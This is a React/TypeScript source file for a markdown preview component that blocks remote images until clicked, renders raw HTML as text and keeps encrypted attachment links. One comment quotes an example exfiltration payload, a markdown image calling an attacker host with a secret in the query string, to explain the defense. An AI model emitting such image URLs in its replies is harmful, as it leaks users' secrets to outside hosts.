import { useEffect, useState } from 'react'
import ReactMarkdown, { defaultUrlTransform } from 'react-markdown'
import { attachmentId, resolveAttachment } from '../../lib/attachments.ts'
import remarkGfm from 'remark-gfm'
import { MermaidBlock } from './MermaidBlock.tsx'

// Remote images are NOT loaded automatically. Auto-loading a remote image is the
// classic exfil channel: `![x](https://attacker/p?d=SECRET)` fetches the moment
// it renders. (The engine already refuses to put a secret in a URL, so this is
// defense-in-depth.) data: images carry no network request, so they're inline.
// An encrypted capture: decrypted on this computer, never fetched.
function AttachmentImage({ id, alt }: { id: string; alt?: string }) {
  const [url, setUrl] = useState<string | null | undefined>(undefined)
  useEffect(() => {
    let live = true
    void resolveAttachment(id).then((u) => live && setUrl(u))
    return () => {
      live = false
    }
  }, [id])
  if (url === null) return <span className="text-xs text-faint">🔒 {alt || 'Image'} — can’t be opened (missing or locked)</span>
  // eslint-disable-next-line jsx-a11y/alt-text
  return url ? <img src={url} alt={alt ?? ''} className="my-2 max-h-[28rem] max-w-full rounded" /> : null
}

// Keep xcape-att: links (react-markdown drops unknown protocols by default).
const keepAttachments = (url: string) => (attachmentId(url) ? url : defaultUrlTransform(url))

function SafeImage({ src, alt }: { src?: string; alt?: string }) {
  const [load, setLoad] = useState(false)
  const att = attachmentId(src)
  if (att) return <AttachmentImage id={att} alt={alt} />
  const remote = !!src && /^(https?:)?\/\//i.test(src)
  if (!remote || load) {
    // eslint-disable-next-line jsx-a11y/alt-text
    return <img src={src} alt={alt ?? ''} className="my-2 max-w-full rounded" />
  }
  let host = src
  try {
    host = new URL(src!).host
  } catch {
    /* keep raw */
  }
  return (
    <span className="my-2 inline-flex flex-col gap-1 rounded-md border border-visor-edge bg-visor-dim px-3 py-2 text-xs text-visor">
      <span>🔒 remote image not loaded — {alt || 'image'} · {host}</span>
      <button
        onClick={() => setLoad(true)}
        className="w-max rounded border border-visor-edge px-2 py-0.5 text-visor hover:bg-visor/10"
      >
        Load image
      </button>
    </span>
  )
}

export function Preview({ content, light = false }: { content: string; light?: boolean }) {
  return (
    <div className="md-preview">
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        urlTransform={keepAttachments}
        // No rehype-raw: raw HTML in the reply is rendered as text, never executed.
        components={{
          img: ({ src, alt }) => <SafeImage src={typeof src === 'string' ? src : undefined} alt={alt} />,
          a: ({ href, children }) => (
            <a href={href} target="_blank" rel="noreferrer noopener">
              {children}
            </a>
          ),
          // The code renderer owns its own container; drop react-markdown's <pre> wrapper.
          pre: ({ children }) => <>{children}</>,
          code: ({ className, children }) => {
            const lang = /language-(\w+)/.exec(className || '')?.[1]
            const text = String(children)
            if (lang === 'mermaid') return <MermaidBlock code={text.trim()} light={light} />
            if (lang) {
              return (
                <pre className="md-code">
                  <code>{text.replace(/\n$/, '')}</code>
                </pre>
              )
            }
            return <code className="md-inline">{children}</code>
          },
        }}
      >
        {content}
      </ReactMarkdown>
    </div>
  )
}
